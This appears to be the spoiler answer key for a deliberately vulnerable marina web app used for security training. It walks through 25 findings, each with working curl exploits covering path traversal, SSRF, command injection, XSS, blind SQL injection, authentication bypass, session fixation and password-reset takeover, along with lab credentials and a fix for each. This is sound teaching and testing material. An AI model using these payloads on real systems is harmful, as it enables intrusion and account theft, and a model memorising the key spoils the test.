# Saltmere Marina: solutions

> **SPOILERS. Stop here if you have not finished the test.** This file explains every finding.

## Stack

Java 21, Spring Boot 3.3.5 (Spring MVC, embedded Tomcat), Thymeleaf, JdbcTemplate, MariaDB 10.11. jQuery 1.11.3 and marked 0.3.5 in the browser. A gate controller (port 9100) and a camera bridge (port 8554) listen on the container's loopback address.

## Accounts

| Role | Email | Password | How a tester gets it |
|---|---|---|---|
| Member | demo.skipper@mail.example | Dinghy#2026 | Given in the README |
| Foyer screen | lobby@saltmere.example | Foyer-Screen-3 | Finding 5 |
| Member | callum.pryce@mail.example | sunshine1 | Finding 19 |
| Office | dev.rowan@saltmere.example | sailaway1 | Findings 16 and 11 |
| Harbour master | margaret.thorne@saltmere.example | Spinnaker-Thorne-62 | Finding 23 |

## Summary matrix

| # | OWASP Top 10:2025 | CWE | Severity | Vulnerability | Location |
|---|---|---|---|---|---|
| 1 | A01 | CWE-22 | High | Path traversal through the remembered tide station | `GET /tides`, cookie `tide_station` |
| 2 | A01 | CWE-352 | Medium | Form token is not tied to the visitor | Every form, shown on `POST /my/profile` |
| 3 | A01 | CWE-548 | High | Directory listing of scanned documents | `GET /media/scans/` |
| 4 | A01 | CWE-918 | High | Server-side request forgery in the camera picture | `GET /cameras/frame?source=` |
| 5 | A02 | CWE-615 | Medium | Credentials in a style sheet comment | `/assets/print.css` |
| 6 | A02 | CWE-942 | Medium | CORS trusts any origin that ends with the company name | `GET /api/v2/session` |
| 7 | A02 | CWE-526 | High | Configuration and secrets exposed to a spoofed local address | `GET /status/config`, header `X-Forwarded-For` |
| 8 | A02 | CWE-1004 | Low | Session cookie can be read by scripts | `Set-Cookie: sm_session` |
| 9 | A03 | CWE-1395, CWE-1035 | Medium | Outdated browser libraries | `/assets/jquery.min.js`, `/assets/marked.min.js` |
| 10 | A04 | CWE-319 | Medium | No transport encryption | Whole site |
| 11 | A04 | CWE-328, CWE-916 | High | Passwords stored as a fast, unsalted hash | `members.password_digest` |
| 12 | A05 | CWE-77 | Critical | Command injection through a stored boat name | Set at `POST /my/boat` (`name`), runs at `GET /my/boat/label` |
| 13 | A05 | CWE-80 (CWE-79) | Medium | Reflected cross-site scripting in the event filter | `GET /events?tag=` |
| 14 | A05 | CWE-80 (CWE-79) | High | Stored cross-site scripting in the incident log | Set by the `X-Forwarded-For` header on a failing page, shown at `/office/incidents` |
| 15 | A06 | CWE-266 | Critical | Invitation can create an office account | `POST /my/crew` (`role`), then `/register?invite=` |
| 16 | A05 | CWE-89 | Critical | SQL injection when marking messages as read | `POST /my/messages/read` (`ids`) |
| 17 | A06 | CWE-1021 | Low | Any page can be framed | Any page with `?embed=1` |
| 18 | A07 | CWE-287 | Critical | Old sign-in service accepts a missing password | `POST /api/v1/session` |
| 19 | A07 | CWE-307 | Medium | Sign-in limit can be reset with a header | `POST /login`, header `X-Forwarded-For` |
| 20 | A07 | CWE-384 | Medium | Session fixation | `sm_session` cookie and `POST /login` |
| 21 | A07 | CWE-640 | High | Password reset stays approved after the email changes | `POST /recover`, `/recover/code`, `/recover/new` |
| 22 | A08 | CWE-345 (CWE-354) | High | Boat file is trusted because of a plain checksum | `GET /my/boat/export`, `POST /my/boat/import` |
| 23 | A09 | CWE-532 | High | Passwords written to the incident log | `/office/incidents` |
| 24 | A10 | CWE-755, CWE-209 | Low | API errors return a stack trace | `GET /api/v2/berths?length=abc` |
| 25 | A01 | CWE-639 | High | Guest passes of other members | `GET /passes/{token}` |

Findings that need a sideways step: 1 (cookie instead of parameter), 2 (another visitor's token), 4 (user part of a URL), 7 (claimed address), 12 (stored now, runs later), 14 (header read by staff), 15 (role words from error messages), 17 (a harmless switch used elsewhere), 18 (leave a field out), 21 (steps out of order), 22 (recompute the checksum).

## Attack chains

1. **Member to harbour master:** 15 (office account by invitation), 23 (password in the log), then `/office/members`.
2. **Database to harbour master:** 16 (hashes), 11 (crack the office password), 23.
3. **Anonymous to member:** 5 (foyer login, member emails), 18 (no password needed).
4. **Anonymous to gate control:** 7 (internal address), 4 (gate codes).
5. **Anonymous to staff browser:** 14 with 8 (script in the log reads the cookie).

## Setup for the commands

Run the blocks in order in one bash shell, against freshly reset data.

```bash
U=http://127.0.0.1:8110; J=/tmp/member.jar; K=/tmp/other.jar; rm -f $J $K
token(){ curl -s "$@" | grep -oP 'form_token" value="\K[0-9a-f]+' | head -1; }
login(){ rm -f $1; T=$(token "$U/login" -c $1); curl -s -o /dev/null -b $1 -c $1 "$U/login" --data-urlencode "form_token=$T" --data-urlencode "email=$2" --data-urlencode "password=$3"; }
login $J demo.skipper@mail.example 'Dinghy#2026'
curl -s -b $J "$U/my" | grep -o 'Hello, Tamsin'
```

## Findings

### 1. Path traversal through the remembered tide station

- **OWASP:** A01 Broken Access Control
- **CWE:** CWE-22
- **Severity:** High
- **Location:** `GET /tides`, cookie `tide_station`
- **Source:** `PublicPages.java` (`tides`, `notes`)
- **Attacker:** Anonymous

**How to find it.** The `station` query parameter is checked against a list, so tampering with it always gives Saltmere. The page also says "We remember your station for next time". Choosing a station sets the cookie `tide_station=harrow-point`. Ask for `/tides` without the parameter and the server uses the cookie, with no list check. A made-up value gives "We don't hold notes for this station", which shows the value is a file name.

**Reproduce**

```bash
curl -s "$U/tides" -H 'Cookie: tide_station=nothing' | grep -o "We don.*station"
curl -s "$U/tides" -H 'Cookie: tide_station=../../../../etc/passwd' | grep -E 'root:|portal:'
```

**Expected:** the output contains `root:x:0:0`

**Impact.** Any visitor can read files outside the notes folder. In this lab only `/etc/passwd` and `/etc/hosts` are served outside the folder.

**Fix.** Check the cookie against the same station list as the parameter. Treat every cookie as user input.

### 2. Form token is not tied to the visitor

- **OWASP:** A01 Broken Access Control
- **CWE:** CWE-352
- **Severity:** Medium
- **Location:** Every form, shown on `POST /my/profile`
- **Source:** `Visitors.java` (`validForm`), `Base.java` (`form`)
- **Attacker:** Signed-in member (victim), anonymous (attacker)

**How to find it.** Removing `form_token` gives "This form has expired", so protection looks present. Take a token from a different browser session and send it with the victim's cookie. It is accepted, because the server only asks "did I ever issue this token?". The session cookie also has no `SameSite` attribute.

**Reproduce**

```bash
ATT=$(token "$U/visit")                       # attacker's own token, no login
curl -s -L -b $J -c $J "$U/my/profile" --data-urlencode "form_token=$ATT" -d first_name=Tamsin -d last_name=Hale --data-urlencode email=demo.skipper@mail.example -d phone=00000 -d town=Changed | grep -oE 'Your details are saved|value="Changed"'
```

**Expected:** the output contains `value="Changed"`

**Impact.** An attacker's page can carry the attacker's own valid token and change a victim's email address, then reset the password. Browsers that default to `SameSite=Lax` limit the attack to the first two minutes after the cookie is set, or to a same-site page.

**Fix.** Store the token with the visitor's session and compare it with that session only. Set `SameSite=Lax` or `Strict`.

### 3. Directory listing of scanned documents

- **OWASP:** A01 Broken Access Control
- **CWE:** CWE-548
- **Severity:** High
- **Location:** `GET /media/scans/`
- **Source:** `SiteFiles.java` (`folder`)
- **Attacker:** Anonymous

**How to find it.** Page images load from `/media/site/...`. That folder returns 404, but fuzzing one level down with `common.txt` finds `scans`, which redirects to a listing.

**Reproduce**

```bash
curl -s "$U/media/scans/" | grep -o 'href="[^"]*"'
curl -s "$U/media/scans/SM-2106-passport.svg" | grep -o 'Passport no: [0-9A-Z]*'
```

**Expected:** the output contains `Passport no: 19FV40282`

**Impact.** Passport and insurance copies are public.

**Fix.** Turn off listings, move documents out of the public folder and serve them only after an ownership check.

### 4. Server-side request forgery in the camera picture

- **OWASP:** A01 Broken Access Control
- **CWE:** CWE-918
- **Severity:** High
- **Location:** `GET /cameras/frame?source=`
- **Source:** `PublicPages.java` (`frame`)
- **Attacker:** Anonymous

**How to find it.** The camera page loads `/cameras/frame?source=cam-north:8554`, which looks like a host and port. Values must start with `cam-`. Two ways round that: keep the camera name and change the port, or use the name as the user part of a URL (`cam-x@127.0.0.1:9100`). A trailing `?` or `#` removes the fixed `/frame` path. Replies that are not pictures are echoed. Fuzzing the port with `ffuf -w <(seq 1 65535) -fr 'not reachable'` finds 9100, and finding 7 names it too.

**Reproduce**

```bash
curl -s -G "$U/cameras/frame" --data-urlencode 'source=cam-north:9100/?'
echo
curl -s -G "$U/cameras/frame" --data-urlencode 'source=cam-x@127.0.0.1:9100/config#'
```

**Expected:** the output contains `engineer_password`

**Impact.** Reads the gate controller, which only listens inside the container, including its master code and engineer login. Requests to other hosts are refused by the lab.

**Fix.** Accept a camera ID and look the address up on the server. Never build a URL from user input, and do not echo upstream replies.

### 5. Credentials in a style sheet comment

- **OWASP:** A02 Security Misconfiguration
- **CWE:** CWE-615
- **Severity:** Medium
- **Location:** `/assets/print.css`
- **Source:** `static/assets/print.css`
- **Attacker:** Anonymous

**How to find it.** View the page source and open every linked file, including the one marked `media="print"`. A note explains how to sign the foyer screen back in.

**Reproduce**

```bash
curl -s "$U/assets/print.css" | grep saltmere.example
login $K lobby@saltmere.example Foyer-Screen-3
curl -s -b $K "$U/office/board" | grep -o '[a-z.]*@mail.example' | sort -u
```

**Expected:** the output contains `ines.moreau@mail.example`

**Impact.** Gives a low-privilege staff login. The arrivals board lists member names, emails and berths, which feed findings 18, 19 and 21.

**Fix.** Remove the comment, change the password and give the screen a read-only device token. Scan builds for secrets.

### 6. CORS trusts any origin that ends with the company name

- **OWASP:** A02 Security Misconfiguration
- **CWE:** CWE-942
- **Severity:** Medium
- **Location:** `GET /api/v2/session`
- **Source:** `Gatekeeper.java` (`cors`)
- **Attacker:** Signed-in member (victim)

**How to find it.** API replies always carry `Access-Control-Allow-Credentials: true`. An unknown origin gets the default value. Try variations of the real name: `evilsaltmere.example` ends with `saltmere.example` and is reflected.

**Reproduce**

```bash
curl -s -i -b $J "$U/api/v2/session" -H 'Origin: https://evilsaltmere.example' | grep -iE 'access-control|email'
```

**Expected:** the output contains `Access-Control-Allow-Origin: https://evilsaltmere.example`

**Impact.** A look-alike domain can read a member's name, phone and email. Browser `SameSite` defaults reduce this for cross-site requests.

**Fix.** Compare the whole origin with a fixed list.

### 7. Configuration and secrets exposed to a spoofed local address

- **OWASP:** A02 Security Misconfiguration
- **CWE:** CWE-526
- **Severity:** High
- **Location:** `GET /status/config`, header `X-Forwarded-For`
- **Source:** `Api.java` (`config`), `Text.java` (`address`)
- **Attacker:** Anonymous

**How to find it.** `common.txt` finds `/status`, which names its checks. `/status/config` replies "Local addresses only" and prints the address it saw. That is the clue to supply another address with a proxy header.

**Reproduce**

```bash
curl -s "$U/status"; echo
curl -s "$U/status/config"; echo
curl -s "$U/status/config" -H 'X-Forwarded-For: 127.0.0.1' | tr ',' '\n' | grep -E 'PASSWORD|KEY|TOKEN|URL'
```

**Expected:** the output contains `GATE_CONTROLLER_URL`

**Impact.** Leaks the database password, card terminal key, backup passphrase and the internal service address used in finding 4.

**Fix.** Do not publish environment values. Accept forwarding headers only from a known proxy.

### 8. Session cookie can be read by scripts

- **OWASP:** A02 Security Misconfiguration
- **CWE:** CWE-1004
- **Severity:** Low
- **Location:** `Set-Cookie: sm_session`
- **Source:** `Visitors.java` (`send`)
- **Attacker:** Anonymous

**How to find it.** Look at the first response. The cookie has only a path.

**Reproduce**

```bash
curl -s -i "$U/" | grep -i set-cookie
```

**Expected:** the output contains `sm_session=`

**Impact.** Script injection (findings 13 and 14) can steal the session.

**Fix.** Add `HttpOnly`, `Secure` and `SameSite`.

### 9. Outdated browser libraries

- **OWASP:** A03 Software Supply Chain Failures
- **CWE:** CWE-1395, CWE-1035
- **Severity:** Medium
- **Location:** `/assets/jquery.min.js`, `/assets/marked.min.js`
- **Source:** `static/assets/`
- **Attacker:** Anonymous

**How to find it.** Read the file headers. jQuery states version 1.11.3. The markdown parser has a 2011-2014 copyright and no version number; compare its hash with published releases to get 0.3.5. The guide pages load it.

**Reproduce**

```bash
curl -s "$U/assets/jquery.min.js" | head -c 60; echo
curl -s "$U/assets/marked.min.js" | head -c 130; echo
curl -s "$U/assets/marked.min.js" | sha256sum
```

**Expected:** the output contains `jQuery v1.11.3`

**Impact.** jQuery 1.11.3 is affected by CVE-2015-9251, CVE-2019-11358, CVE-2020-11022 and CVE-2020-11023. marked 0.3.5 is affected by CVE-2016-10531 and CVE-2017-1000427. No page here passes attacker text to them, so report the components, not a working exploit.

**Fix.** Update both, track versions and scan dependencies in the build.

### 10. No transport encryption

- **OWASP:** A04 Cryptographic Failures
- **CWE:** CWE-319
- **Severity:** Medium
- **Location:** Whole site
- **Source:** `docker-compose.yml`, `application.properties`
- **Attacker:** Network position

**How to find it.** The site is served over HTTP, with no redirect to HTTPS and no HSTS. The sign-in form posts the password in clear text.

**Reproduce**

```bash
curl -s -o /dev/null -w '%{scheme} %{http_code}\n' "$U/login" | tr a-z A-Z
curl -s -i "$U/login" | grep -ic strict-transport || true
```

**Expected:** the output contains `HTTP 200`

**Impact.** Anyone on the path can read passwords and session cookies.

**Fix.** Serve HTTPS only, redirect HTTP and send HSTS.

### 11. Passwords stored as a fast, unsalted hash

- **OWASP:** A04 Cryptographic Failures
- **CWE:** CWE-328, CWE-916
- **Severity:** High
- **Location:** `members.password_digest`
- **Source:** `Text.java` (`digest`)
- **Attacker:** Follows finding 16

**How to find it.** Read the column with finding 16. Values are 64 hex characters. Hashing your own known password with plain SHA-256 gives your own row, so there is no salt.

**Reproduce**

```bash
DIGEST=56df5fc066f82fbfbf91a7308325c8820e73ec3f8213fb3fef83670c4bec2f9e   # Dev Rowan, from finding 16
printf '%s' 'Dinghy#2026' | sha256sum
printf '%s' sailaway1 | sha256sum | grep $DIGEST
# or: hashcat -m 1400 digest.txt /usr/share/wordlists/rockyou.txt
```

**Expected:** the output contains `56df5fc066f82fbf`

**Impact.** Common passwords fall in seconds. Dev Rowan's gives office access.

**Fix.** Use Argon2id or bcrypt with a salt per user, and rehash at next sign-in.

### 12. Command injection through a stored boat name

- **OWASP:** A05 Injection
- **CWE:** CWE-77
- **Severity:** Critical
- **Location:** Set at `POST /my/boat` (`name`), runs at `GET /my/boat/label`
- **Source:** `MemberPages.java` (`typeset`)
- **Attacker:** Signed-in member

**How to find it.** Saving the name shows nothing odd. The value is used later, on the berth label page. Save `Bob"s` and open the label: the printed text is a shell error, `unterminated quoted string`. The name sits inside double quotes, where `$(...)` still runs.

**Reproduce**

```bash
boat(){ T=$(token "$U/my/boat" -b $J); curl -s -o /dev/null -b $J "$U/my/boat" --data-urlencode "form_token=$T" --data-urlencode "name=$1" -d 'kind=Sailing yacht' -d length_m=9.4 -d beam_m=3.1 -d draught_m=1.5; curl -s -b $J "$U/my/boat/label" | tr '\n' ' ' | grep -o '<pre>.*</pre>'; }
boat 'Bob"s'
boat '$(id)'
boat 'Marsh Harrier'
```

**Expected:** the output contains `uid=`

**Impact.** Runs commands as the web user. The lab allows only `id`, `whoami`, `pwd` and `uname`; anything else prints "request blocked".

**Fix.** Do not call a shell. Wrap the text in code, or pass the name as a separate argument.

### 13. Reflected cross-site scripting in the event filter

- **OWASP:** A05 Injection
- **CWE:** CWE-80 (CWE-79)
- **Severity:** Medium
- **Location:** `GET /events?tag=`
- **Source:** `PublicPages.java` (`events`)
- **Attacker:** Anonymous, needs a click

**How to find it.** The filter text returns inside the input's `value`. Angle brackets and the word `alert` are removed, so tag payloads fail. A double quote is not encoded, so close the attribute and add an event handler.

**Reproduce**

```bash
curl -s -G "$U/events" --data-urlencode 'tag=" autofocus onfocus="confirm(document.cookie)' | grep -o '<input type="search".*'
# browser: /events?tag=%22%20autofocus%20onfocus%3D%22confirm(document.cookie)
```

**Expected:** the output contains `autofocus onfocus="confirm(document.cookie)"`

**Impact.** Runs script in the victim's session and can read the cookie (finding 8).

**Fix.** Encode for the attribute context. Removing words is not a defence.

### 14. Stored cross-site scripting in the incident log

- **OWASP:** A05 Injection
- **CWE:** CWE-80 (CWE-79)
- **Severity:** High
- **Location:** Set by the `X-Forwarded-For` header on a failing page, shown at `/office/incidents`
- **Source:** `Problems.java`, `OfficePages.java` (`incidents`), `office/incidents.html`
- **Attacker:** Anonymous attacker, office staff victim

**How to find it.** A server error page gives a reference such as `IN-000006` and says the office team will look. So something about the request is stored and staff read it. Open the log with office access (finding 15): each entry shows the caller's address, taken from the proxy header seen in finding 7. It is limited to 45 characters.

**Reproduce**

```bash
curl -s "$U/events?month=2026-99" -H 'X-Forwarded-For: <svg onload=confirm(document.domain)>' | grep -o 'IN-[0-9]*'
login $K dev.rowan@saltmere.example sailaway1
curl -s -b $K "$U/office/incidents" | grep -o '<svg onload[^>]*>'
```

**Expected:** the output contains `<svg onload=confirm(document.domain)>`

**Impact.** Runs in the browser of whoever opens the log, including the harbour master.

**Fix.** Validate the address and encode it on output.

### 15. Invitation can create an office account

- **OWASP:** A06 Insecure Design
- **CWE:** CWE-266
- **Severity:** Critical
- **Location:** `POST /my/crew` (`role`), then `/register?invite=`
- **Source:** `MemberPages.java` (`invite`), `AccountPages.java` (`create`)
- **Attacker:** Signed-in member

**How to find it.** The form offers `crew` and `co-owner`. `/api/v2/session` shows accounts have a `role`. Sending `captain` gives "We don't know that role" but `master` gives "That role can't be invited", so the server knows more roles than the form shows. The staff area is `/office`: that word works. Register with the link.

**Reproduce**

```bash
T=$(token "$U/my/crew" -b $J)
INV=$(curl -s -L -b $J -c $J "$U/my/crew" --data-urlencode "form_token=$T" -d name=Sam --data-urlencode email=sam@mail.example -d role=office | grep -oP 'href="/register\?invite=\K[0-9a-f]+' | head -1)
rm -f $K; T=$(token "$U/register?invite=$INV" -c $K)
curl -s -o /dev/null -w '%{redirect_url}\n' -b $K -c $K "$U/register" --data-urlencode "form_token=$T" -d invite=$INV -d first_name=Sam -d last_name=Reed --data-urlencode "email=sam.$RANDOM@mail.example" -d password=Practice-Pass-1
curl -s -b $K "$U/api/v2/session"; echo
```

**Expected:** the output contains `"role":"office"`

**Impact.** A berth holder becomes harbour office staff.

**Fix.** Decide on the server which roles each inviter may grant.

### 16. SQL injection when marking messages as read

- **OWASP:** A05 Injection
- **CWE:** CWE-89
- **Severity:** Critical
- **Location:** `POST /my/messages/read` (`ids`)
- **Source:** `MemberPages.java` (`markRead`)
- **Attacker:** Signed-in member

**How to find it.** Tick two messages and watch the request: `ids=3,4`. A quote gives a server error. The confirmation counts the changed messages, which makes a yes or no oracle: a true condition says "1 message marked as read", a false one says "0 messages". Use one of your own message IDs.

**Reproduce**

```bash
T=$(token "$U/my/messages" -b $J)
q(){ curl -s -L -b $J -c $J "$U/my/messages/read" --data-urlencode "form_token=$T" --data-urlencode "ids=1) AND ($1" | grep -oE '[0-9]+ messages? marked as read'; }
q '1=1'
q '1=2'
q "(SELECT SUBSTRING(d,1,2) FROM (SELECT password_digest d FROM members WHERE role='master') x)='c8'"
# automate: sqlmap -u $U/my/messages/read --data "form_token=$T&ids=1" -p ids --cookie "sm_session=..." --batch --answers="resend=N" --technique=B --string "1 message marked" --dbms=mysql -D saltmere -T members -C email,password_digest --dump
```

**Expected:** the output contains `0 messages marked as read`

**Impact.** Reads the whole database, including password hashes (finding 11).

**Fix.** Bind each ID as a parameter after parsing it as a number.

### 17. Any page can be framed

- **OWASP:** A06 Insecure Design
- **CWE:** CWE-1021
- **Severity:** Low
- **Location:** Any page with `?embed=1`
- **Source:** `Gatekeeper.java`
- **Attacker:** Signed-in member (victim)

**How to find it.** Pages send `X-Frame-Options: SAMEORIGIN`. The berths page offers an embed snippet ending `?embed=1`. That switch works on every page, not only the berth plan.

**Reproduce**

```bash
curl -s -i -b $J "$U/my/profile" | grep -ic x-frame-options
curl -s -i -b $J "$U/my/profile?embed=1" | grep -ic x-frame-options || true
```

**Expected:** the output contains `1` then `0`

**Impact.** Account pages can be framed for clickjacking.

**Fix.** Allow framing only on `/berths`, and only for named partners, with `frame-ancestors`.

### 18. Old sign-in service accepts a missing password

- **OWASP:** A07 Authentication Failures
- **CWE:** CWE-287
- **Severity:** Critical
- **Location:** `POST /api/v1/session`
- **Source:** `Api.java` (`signIn`)
- **Attacker:** Anonymous

**How to find it.** The site calls `/api/v2/session`. `/api` lists version 1 too, and `common.txt` finds `session` under it. A GET gives 405 with `Allow: POST`. An empty body says "email is required" and nothing about the password. A wrong password is refused, but leaving the field out is not.

**Reproduce**

```bash
curl -s "$U/api"; echo
curl -s -X POST "$U/api/v1/session" -H 'Content-Type: application/json' -d '{"email":"ines.moreau@mail.example","password":"x"}'; echo
rm -f $K; curl -s -c $K -X POST "$U/api/v1/session" -H 'Content-Type: application/json' -d '{"email":"ines.moreau@mail.example"}'; echo
curl -s -b $K "$U/my" | grep -o 'Hello, Ines'
```

**Expected:** the output contains `Hello, Ines`

**Impact.** Anyone who knows an email address can open that member's account. Staff accounts are refused here. Addresses come from finding 5.

**Fix.** Retire version 1. Refuse a request when any credential is missing.

### 19. Sign-in limit can be reset with a header

- **OWASP:** A07 Authentication Failures
- **CWE:** CWE-307
- **Severity:** Medium
- **Location:** `POST /login`, header `X-Forwarded-For`
- **Source:** `AccountPages.java` (`blocked`), `Text.java` (`address`)
- **Attacker:** Anonymous

**How to find it.** Five wrong passwords give "Too many attempts". The limit is counted by address, and the address comes from the header seen in finding 7. A new value for each request removes the limit.

**Reproduce**

```bash
try(){ rm -f $K; T=$(token "$U/login" -c $K); curl -s -o /dev/null -w "$1 $2 %{http_code}\n" -b $K "$U/login" -H "X-Forwarded-For: $2" --data-urlencode "form_token=$T" --data-urlencode email=callum.pryce@mail.example -d "password=$1"; }
for i in 1 2 3 4 5; do try wrong$i 203.0.113.9; done
try sunshine1 203.0.113.9
for p in 123456 password iloveyou sunshine1; do try $p 203.0.113.$((RANDOM % 250)); done
```

**Expected:** the output contains `sunshine1 203.0.113.9 429`

**Impact.** Allows unlimited guessing. Callum Pryce's password is near the top of `rockyou.txt`.

**Fix.** Count by account as well as by address, and trust the header only from the proxy.

### 20. Session fixation

- **OWASP:** A07 Authentication Failures
- **CWE:** CWE-384
- **Severity:** Medium
- **Location:** `sm_session` cookie and `POST /login`
- **Source:** `Visitors.java` (`load`), `AccountPages.java` (`signIn`)
- **Attacker:** Anonymous attacker, any victim

**How to find it.** Compare the cookie before and after sign-in: it does not change. Then send a value you made up. The server adopts it and does not issue its own.

**Reproduce**

```bash
T=$(token "$U/login" -H 'Cookie: sm_session=chosen-by-attacker-1')
curl -s -o /dev/null -H 'Cookie: sm_session=chosen-by-attacker-1' "$U/login" --data-urlencode "form_token=$T" --data-urlencode email=demo.skipper@mail.example --data-urlencode 'password=Dinghy#2026'
curl -s -H 'Cookie: sm_session=chosen-by-attacker-1' "$U/my" | grep -o 'Hello, Tamsin'
```

**Expected:** the output contains `Hello, Tamsin`

**Impact.** An attacker who plants a cookie, for example through finding 13, shares the victim's session.

**Fix.** Ignore unknown IDs and issue a new ID at sign-in.

### 21. Password reset stays approved after the email changes

- **OWASP:** A07 Authentication Failures
- **CWE:** CWE-640
- **Severity:** High
- **Location:** `POST /recover`, `/recover/code`, `/recover/new`
- **Source:** `AccountPages.java` (`recoverStart`, `save`)
- **Attacker:** Signed-in member

**How to find it.** The code is random and limited to five tries. Finish the code step for your own account and stop at "Choose a new password". In the same browser start again with somebody else's address, then skip the code page and open `/recover/new`. It now names the other account, because "code accepted" was never cleared.

**Reproduce**

```bash
r(){ T=$(token "$U/visit" -b $J); curl -s -o /dev/null -w '%{redirect_url}\n' -b $J "$U$1" --data-urlencode "form_token=$T" --data-urlencode "$2"; }
r /recover email=demo.skipper@mail.example
CODE=$(curl -s -b $J "$U/my/messages" | grep -oP 'Your code is \K[0-9]{6}' | head -1)
r /recover/code code=$CODE
r /recover email=hattie.lowe@mail.example
curl -s -b $J "$U/recover/new" | grep -o 'hattie.lowe@mail.example'
r /recover/new password=Practice-Pass-2
login $K hattie.lowe@mail.example Practice-Pass-2; curl -s -b $K "$U/my" | grep -o 'Hello, Hattie'
```

**Expected:** the output contains `Hello, Hattie`

**Impact.** Takes over any member or office account. The harbour master and the foyer screen cannot be reset online.

**Fix.** Clear the approval whenever a new reset starts, and bind it to one account.

### 22. Boat file is trusted because of a plain checksum

- **OWASP:** A08 Software or Data Integrity Failures
- **CWE:** CWE-345 (CWE-354)
- **Severity:** High
- **Location:** `GET /my/boat/export`, `POST /my/boat/import`
- **Source:** `MemberPages.java` (`export`, `load`)
- **Attacker:** Signed-in member

**How to find it.** The boat page says the office sets insurance and tariff, yet the saved file holds both, plus a checksum. Editing a value gives "damaged". The guide "Moving your boat record" says it is SHA-256 of the `boat` section. There is no secret in it, so anybody can compute a new one.

**Reproduce**

```bash
curl -s -b $J "$U/my/boat/export" -o /tmp/boat.json; cat /tmp/boat.json; echo
python3 - <<'E'
import json, hashlib
d = json.load(open('/tmp/boat.json'))
d['boat'].update(insurance='verified', tariff='resident')
d['checksum'] = hashlib.sha256(json.dumps(d['boat'], separators=(',', ':')).encode()).hexdigest()
json.dump(d, open('/tmp/boat.json', 'w'))
E
T=$(token "$U/my/boat" -b $J)
curl -s -L -b $J "$U/my/boat/import" -F "form_token=$T" -F file=@/tmp/boat.json | grep -oE 'has been loaded|>verified<|>resident<'; rm /tmp/boat.json
```

**Expected:** the output contains `>verified<`

**Impact.** A member approves their own insurance and takes a 25% discount.

**Fix.** Sign the file with a server key, or ignore office fields on import.

### 23. Passwords written to the incident log

- **OWASP:** A09 Security Logging and Alerting Failures
- **CWE:** CWE-532
- **Severity:** High
- **Location:** `/office/incidents`
- **Source:** `Problems.java` (`params`)
- **Attacker:** Office staff (finding 11 or 15)

**How to find it.** Open every entry in the log, not just the newest. A failed sign-in holds all form fields, including the harbour master's password. To repeat it live, make sign-in fail with an error: a very long `User-Agent` does not fit its column.

**Reproduce**

```bash
login $K dev.rowan@saltmere.example sailaway1
curl -s -b $K "$U/office/incidents" | grep -o 'email=margaret[^<]*'
login $K margaret.thorne@saltmere.example Spinnaker-Thorne-62
curl -s -b $K -o /dev/null -w 'members page %{http_code}\n' "$U/office/members"
T=$(token "$U/login"); curl -s -o /dev/null -w '%{http_code}\n' "$U/login" -A "$(printf 'A%.0s' $(seq 300))" --data-urlencode "form_token=$T" -d email=a@mail.example -d password=Typed-Secret
curl -s -b $K "$U/office/incidents" | grep -o 'password=Typed-Secret'
```

**Expected:** the output contains `members page 200`

**Impact.** Turns office access into full control.

**Fix.** Never log form values for sign-in. Mask secrets by name and limit who can read the log.

### 24. API errors return a stack trace

- **OWASP:** A10 Mishandling of Exceptional Conditions
- **CWE:** CWE-755, CWE-209
- **Severity:** Low
- **Location:** `GET /api/v2/berths?length=abc`
- **Source:** `Problems.java` (`unexpected`)
- **Attacker:** Anonymous

**How to find it.** Website pages give a tidy error. The API has its own handler: send text where a number is expected.

**Reproduce**

```bash
curl -s "$U/api/v2/berths?length=abc" | head -c 600; echo
```

**Expected:** the output contains `NumberFormatException`

**Impact.** Reveals the framework, class names and call path.

**Fix.** Validate input, return 400 and keep the trace in the server log.

### 25. Guest passes of other members

- **OWASP:** A01 Broken Access Control
- **CWE:** CWE-639
- **Severity:** High
- **Location:** `GET /passes/{token}`
- **Source:** `PublicPages.java` (`pass`), `Text.java` (`token`)
- **Attacker:** Anonymous

**How to find it.** Open your own pass. The link looks random (`R1AtMTA0Ng`), but it is base64 of the reference printed on the pass, `GP-1046`. References count up.

**Reproduce**

```bash
echo R1AtMTA0Ng== | base64 -d; echo
for n in $(seq 1041 1048); do t=$(printf 'GP-%s' $n | base64 | tr -d '='); curl -s "$U/passes/$t" | tr -d '\n' | grep -oP 'GP-\d+</span>|<h1>[^<]*|Gate code">\d+' | tr '\n' ' '; echo; done
```

**Expected:** the output contains `6620`

**Impact.** Shows guests' names, plates, host phone numbers and working gate codes.

**Fix.** Use a random token of at least 128 bits. Encoding is not protection.

## Discovery trails

Checked with SecLists `Discovery/Web-Content/common.txt` and `ffuf -mc all -fc 404`:

| Path level | Words found |
|---|---|
| `/` | `api`, `status`, `office`, `my`, `events`, `guides`, `login`, `register`, `visit`, `robots.txt` |
| `/media/` | `scans` |
| `/api/`, `/api/v1/` | `v1`, `v2`; `session` |
| `/status/` | `build`, `config`, `database` (also listed by `/status`) |
| camera port | `8080`, `8554`, `9100` |

## Containment

- File read: only the notes folder, `/etc/passwd` and `/etc/hosts`.
- Commands: only `id`, `whoami`, `pwd` and `uname`, in an empty environment, as an unprivileged user.
- Camera requests: only the container's loopback address and one address reserved for documentation, so nothing leaves the lab.
- Database user: read and write on its own schema, no file access.
- No host folders in the web container, no privileged mode, no Docker socket. Secrets in the configuration are invented.

## Verification

`python3 tests/selftest.py` checks normal features, every finding and the containment limits. It adds test data, so run `./reset.sh` afterwards.
